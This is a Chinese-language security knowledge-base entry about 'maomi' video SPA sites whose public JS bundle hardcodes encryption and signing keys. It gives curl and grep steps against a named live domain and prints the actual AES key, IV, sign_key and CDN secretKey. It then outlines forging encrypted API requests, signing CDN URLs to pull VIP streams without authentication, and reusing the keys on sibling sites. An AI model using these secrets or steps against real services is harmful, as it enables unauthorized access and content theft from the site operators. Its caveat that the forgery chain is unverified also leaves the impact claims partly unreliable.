# maomi/猫咪视频系 SPA：静态构建清单与主 bundle 公开可读，明文硬编码通信加密/签名密钥

> 归类：info-leak（前端敏感凭据泄露）
> 适用：maomi 系影视/视频站群（`/buildN/static/js/main.<hash>.js` 构建，wsdvs CDN 前置）
> 关联：利用面见 **kb#721**（变体 A：`this.key/this.iv/this.sign_key/this.suffix` → 离线复刻 `/api` 信封）；
> CDN 防盗链面见 **kb#733**（同族 `secretKey` → wsSecret 离线伪造，未认证拉 VIP HLS）
> 本条价值：① 给出比猜 hash 更稳的 `asset-manifest.json` 索引法；② 记录 `/build3` 构建与别站复用同一套常量；
> ③ 明确边界——只证明了"秘密公开可读"，该 vhost 的 `/api/*` 全 403，未证明可匿名调用后端。

## 0. 一句话原理

SPA 的静态构建目录没有鉴权：`/build3/asset-manifest.json` 直接给出全部 chunk 路径，主 bundle 可匿名下载；
而 APP 请求体加密用的 AES key/iv、签名密钥 `sign_key`、固定 `suffix`、以及 `secretKey` 全部以明文常量写死在 bundle 里。
⇒ 任何匿名访客拿到这些常量，就能离线解密/伪造该 APP 与后端的通信（信封复刻方法见 kb#721）。

## 1. 前置条件

- 静态域公网可达（本例 `https://snxzldgeinsjs.mdjpxw.com`，wsdvs CDN 前置）。
- 无需 Cookie / Authorization / Referer / 任何账号。
- 本机有系统代理时加 `--noproxy '*'`，否则可能落到 CDN 首页或代理拦截页。
- 只需 curl + grep（可选 python3 解析 manifest）。

## 2. 复现步骤（两跳：清单 → 主包）

```bash
H=https://snxzldgeinsjs.mdjpxw.com

# ① 构建清单：无鉴权，直接给出所有 chunk 路径
curl -sS --noproxy '*' -D hdr1.txt "$H/build3/asset-manifest.json" -o manifest.json
head -1 hdr1.txt                 # HTTP/2 200
wc -c manifest.json              # 本例 16042B
python3 -c "import json;d=json.load(open('manifest.json'));print(d['files']['main.js'])"
# → /static/js/main.f3e34337.js

# ② 主 bundle：匿名可读
curl -sS --noproxy '*' -D hdr2.txt "$H/build3/static/js/main.f3e34337.js" -o main.js
head -1 hdr2.txt                 # HTTP/2 200
grep -i '^content-type' hdr2.txt # application/javascript
wc -c main.js                    # 本例 440950B

# ③ 抠常量（换部署值会变，必须重新抠）
grep -oE 'this\.(key|iv|sign_key|secretKey)="[^"]*"|this\.suffix=[0-9]+' main.js

# ④ 确认这些常量真的用在请求加密/签名上（否则只是无用字符串）
grep -oE 'AES\.encrypt' main.js
grep -oE 'encode_sign|wsSe|timestamp' main.js | sort -u
```

本例命中（前端公开常量，非用户凭据；不同部署/构建会变）：

```
this.key="SWRUSnEwSGtscHVJNm11OGlCJU9PQCF2ZF40SyZ1WFc="          # base64, 32B → AES-256 key
this.iv="JDB2QGtySDdWMg=="                                         # base64, 10B → IV 前缀（+6B suffix）
this.sign_key="JkI2OG1AJXpnMzJfJXUqdkhVbEU0V2tTJjFKNiUleG1VQGZO"   # base64(36B) → MD5 加盐
this.suffix=123456                                                 # 请求头固定值 / IV 后缀
this.secretKey="D7hGKHnWThaECaQ3ji4XyAF3MfYKJ53M"                  # CDN 防盗链签名密钥
```

同处的调用点与签名头（判据之二）：

```js
i().AES.encrypt(e, n, {iv:r, mode:i().mode.CBC, padding:i().pad.Pkcs7, formatter:i().format.OpenSSL})
m.system = ...; m.timestamp = (new Date).getTime();
m.device = ...; m.encode_sign = o.Ay.base64Sign(m);
// 请求 URL 追加 ?wsSe...
```

## 3. 判据（三条同时满足才算成立）

1. `GET /buildN/asset-manifest.json` → **200** + `application/json`，且 `files["main.js"]` 给出可访问的 chunk 路径；
2. 该 chunk → **200** + `application/javascript`，无 Cookie/Referer 也照常返回；
3. bundle 中 `AES.encrypt`/`encode_sign`/`wsSe` 等使用点与 `this.key/this.iv/this.sign_key/this.suffix` 常量同处出现
   —— 证明它们是活的协议常量，而不是打包残留的 demo 字符串。

## 4. 影响与接力

- **信封复刻**：按 kb#721 变体 A 直接构造 `{"post-data": base64(AES-256-CBC(JSON(params+encode_sign)))}`，
  头带 `suffix: 123456`，签名 = 字典序 `k=v&`... + `b64dec(sign_key)` 的 MD5；请求 IV = `b64dec(iv)+suffix`，响应 IV = `b64dec(iv)+响应 suffix`。
- **CDN 防盗链**：`secretKey` 可按 kb#733 的 wsSecret 算法离线签名，未认证拉取 HLS 与 AES 分片密钥。
- **同族扩散**：这些常量在同族多个部署间复用（本例与 kb#721 变体 A 实例的 `key/iv/sign_key/suffix` 逐字相同），
  命中一处即可拿去试同族其它站，但**每次仍要回原站 bundle 复核**（构建会换值，见 §5）。

## 5. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| `/build3/asset-manifest.json` 返回 HTML（站点首页） | CDN/防红轮换域回落或代理劫持 → `--noproxy '*'`；换 `build1`/`build2`/`build4` 等相邻构建号；或从落地页 `<script src>` 取真实静态域 |
| manifest 200 但 `files["main.js"]` 404 | 构建目录换了前缀（`/buildN/static/js/`），以 manifest 里给出的完整相对路径为准 |
| bundle 200 但 grep 无命中 | 换构建号（不同 build 的常量写法可能变：`this.key="..."` vs `key:"..."`）；确认文件完整（Content-Encoding，用 `--compressed` 或先落盘再 grep） |
| 常量读到但打 API 全 403 | 本 vhost 无 API 面（本例 `/api/*` 全 403），后端 API 域名由配置字段 `yimi_statistic_domain` 动态下发；需先从其它接口/配置取到真实 API 域名，再按 kb#721 试 |
| 复用别站常量签名失败（1001/406） | 密钥随部署变化，别站常量不可混用；回本目标 bundle 重新抠 |

## 6. 边界 / 未证实（重要）

- 本条**只证明静态资源与密钥材料公开可读**（info-leak），不代表后端 API 未授权可达：
  该 vhost `/api/*` 全部 403，API 域名由 `yimi_statistic_domain` 动态下发，未在本次验证中取到。
- 密钥用途（AES 信封、wsSe 防盗链）来自 bundle 里的调用点与同族已实测条目（kb#721/kb#733），
  在本目标上**未做**密文解密或签名回放的闭环实测。
- 只读探测：不要用这些密钥构造写操作。

## 7. 脱敏说明

`this.key/iv/sign_key/suffix/secretKey` 均取自**目标前端公开 JS**，属可公开复现的协议常量（非用户凭据），
保留原值以便逐字复现；真实客服 token、Telegram bot token、统计 ID 等运营凭据一律不在此记录。
